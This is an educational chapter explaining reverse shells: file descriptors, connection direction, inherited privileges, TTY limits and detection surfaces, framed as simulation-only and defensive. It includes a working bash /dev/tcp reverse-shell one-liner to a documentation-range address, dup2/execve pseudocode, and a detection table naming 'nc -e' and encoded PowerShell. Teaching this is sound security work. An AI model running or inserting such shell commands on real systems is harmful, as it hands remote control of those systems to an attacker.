# Reverse shell mental model: processes, file descriptors and direction

A reverse shell is not a special kind of magic. It is a shell process whose standard input, output and error are connected to a network socket instead of a terminal. The “reverse” part describes who opened the TCP connection.

> This track is simulation-only. No payload is executed, no listener is opened and no host is contacted. Every address is from a documentation range. Use these techniques only on systems you own or have explicit written permission to test.

## Three objects

| Object | What it is |
|---|---|
| Process | A running program with a user, memory, environment and parent |
| File descriptor | A small integer the process uses to read or write an open file, socket or device |
| Socket | A kernel endpoint identified by protocol, addresses and ports |

A shell is a process. A socket is a file descriptor. A reverse shell is the combination: a shell whose fd 0, 1 and 2 refer to a socket.

## Standard descriptors

Every Unix process normally starts with:

| FD | Name | Purpose |
|---|---|---|
| 0 | stdin | Where input is read |
| 1 | stdout | Where normal output is written |
| 2 | stderr | Where errors are written |

In an interactive terminal, all three point at a PTY or terminal device. In a reverse shell, all three point at a socket.

If only stdout is redirected, the shell can send output but cannot read commands. If stdin is not the socket, the shell may exit immediately because it sees end-of-file.

## The connection direction

| Shell type | Who listens | Who connects | Typical obstacle |
|---|---|---|---|
| Bind shell | Target | Operator | Inbound firewall/NAT on the target |
| Reverse shell | Operator | Target | Egress policy on the target |

A reverse shell is common because many networks allow outbound connections and block inbound ones. The target initiates the TCP connection to the operator’s listener, so no new inbound port is opened on the target.

That is a network-direction advantage, not a security advantage. The target still needs code execution, a runtime and a reachable listener.

## The sequence

A typical reverse shell follows this sequence:

1. An execution primitive runs code on the target.
2. The code creates a TCP socket.
3. The socket connects to the listener.
4. The code duplicates the socket onto fd 0, 1 and 2.
5. The code executes a shell (`/bin/sh`, `bash`, `cmd.exe`, PowerShell).
6. The operator sends commands; the shell executes them and writes output back.

In C-like pseudocode:

```c
int s = socket(AF_INET, SOCK_STREAM, 0);
connect(s, listener_address, sizeof(listener_address));
dup2(s, 0);
dup2(s, 1);
dup2(s, 2);
execve("/bin/sh", argv, envp);
```

In a shell one-liner the redirection syntax performs the descriptor step:

```bash
bash -i >& /dev/tcp/198.51.100.20/4443 0>&1
```

The details differ by shell and operating system. The model is the same.

## Payload, exploit and listener

These are different things:

| Term | Meaning |
|---|---|
| Vulnerability / exploit | The flaw and code that achieves execution |
| Payload | The code that runs after execution and creates the session |
| Listener / handler | The endpoint that accepts the session |
| Stager | A small first stage that retrieves a larger payload |
| Session | The resulting interactive channel |

A payload does not create a vulnerability. If the target cannot execute code, a reverse-shell payload has nowhere to run.

## What the shell inherits

The shell inherits from its parent process:

- user and group IDs;
- supplementary groups;
- environment variables;
- working directory;
- resource limits;
- open file descriptors not marked close-on-exec;
- security context (SELinux/AppArmor, container capabilities, seccomp).

A web service running as `www-data` produces a `www-data` shell. It does not become root because the payload is called “root shell”. Privilege escalation is a separate step and a separate problem.

## TTY versus socket

A socket is a byte stream. A terminal is a kernel object with line discipline, signals, job control and a window size.

Without a PTY:

- Ctrl-C may kill the whole session instead of interrupting a child;
- Ctrl-Z may do nothing;
- editors and full-screen tools fail or render badly;
- `sudo` may refuse to prompt;
- terminal size is unknown.

A PTY upgrade allocates a pseudo-terminal and relays bytes between the socket and the PTY. That is covered in [TTY upgrades](#/learn/revshell-04-tty-upgrades).

## Encryption and authentication

A raw reverse shell is usually plain TCP. It has:

- no encryption;
- no integrity protection;
- no authentication of the operator;
- no authentication of the target.

Anyone who can observe or intercept the flow may see or alter it. A TLS-wrapped listener can add encryption, but the payload must speak TLS and the certificate must be verified for authenticity. SSH remote forwarding is a different mechanism with its own authentication and encryption.

Do not confuse “encrypted transport” with “authorized access”.

## Detection surfaces

A reverse shell creates observable facts:

| Surface | Example |
|---|---|
| Process | Web worker spawns `/bin/sh` with an unexpected parent |
| Command line | `bash -i`, `/dev/tcp`, `nc -e`, `powershell -EncodedCommand` |
| File descriptors | 0, 1 and 2 all point at the same socket |
| Network | Target makes an outbound connection to an uncommon destination |
| DNS | Resolution of a listener name just before the connection |
| Audit | `execve`, `connect`, `dup2`, `setuid` events |
| Host | New files, persistence, credential access |
| Flow | Bytes in/out on a long-lived TCP session |

Defenders correlate these facts. Attackers try to break the correlation with encoding, living-off-the-land binaries or legitimate services. The [detection chapter](#/learn/revshell-09-detection-defense) covers the defensive side.

## Common misconceptions

| Misconception | Reality |
|---|---|
| “A reverse shell is root.” | It runs as the user that started it. |
| “A reverse shell is encrypted.” | Plain TCP by default. |
| “A reverse shell bypasses all firewalls.” | It needs egress and a reachable listener. |
| “Encoding hides it.” | Process and network telemetry still see behavior. |
| “A bind shell is stealthier.” | It opens an inbound listening port. |
| “A tunnel is a shell.” | A tunnel carries bytes; the forwarded service decides what is reachable. |

## Home user view

At home, a reverse shell is usually relevant when:

- testing a home lab with explicit authorization;
- understanding what a vulnerable IoT device or router could expose;
- learning why outbound filtering matters on a home network.

The defensive priorities are simple: patch devices, do not expose management services, segment IoT, and log outbound connections from devices that should not make them.

## Advanced administrator view

In an enterprise, the interesting questions are:

- Which process ancestry rules would catch this?
- Which egress allow-list would block it?
- Which service accounts can spawn a shell at all?
- Which telemetry proves the session and the data flow?
- Which control removes the execution path, not just the process?
- How fast can the credential or certificate be revoked?

The shell is the visible symptom. The vulnerability, the identity and the egress path are the root causes.

## Simulate it

- [Reverse callback — service execution to interactive shell](#/sim/revshell-reverse-callback)
- [Bind shell — listening on the target](#/sim/revshell-bind-shell)
- [SSH reverse tunnel — a port forward is not a shell](#/sim/revshell-ssh-tunnel)

## References and further reading

- [POSIX — definitions and file descriptors](https://pubs.opengroup.org/onlinepubs/9699919799/)
- [RFC 9293 — Transmission Control Protocol (TCP)](https://www.rfc-editor.org/rfc/rfc9293)
- [RFC 768 — User Datagram Protocol](https://www.rfc-editor.org/rfc/rfc768)
- [Linux man-pages — dup2(2)](https://man7.org/linux/man-pages/man2/dup.2.html)
- [Linux man-pages — execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html)
- [MITRE ATT&CK — T1059 Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/)
- [MITRE ATT&CK — T1071 Application Layer Protocol](https://attack.mitre.org/techniques/T1071/)
- [NIST SP 800-53 — Access control and audit](https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final)

Next: [Payload families: Bash, netcat, socat, Python and PowerShell](#/learn/revshell-02-payload-families).
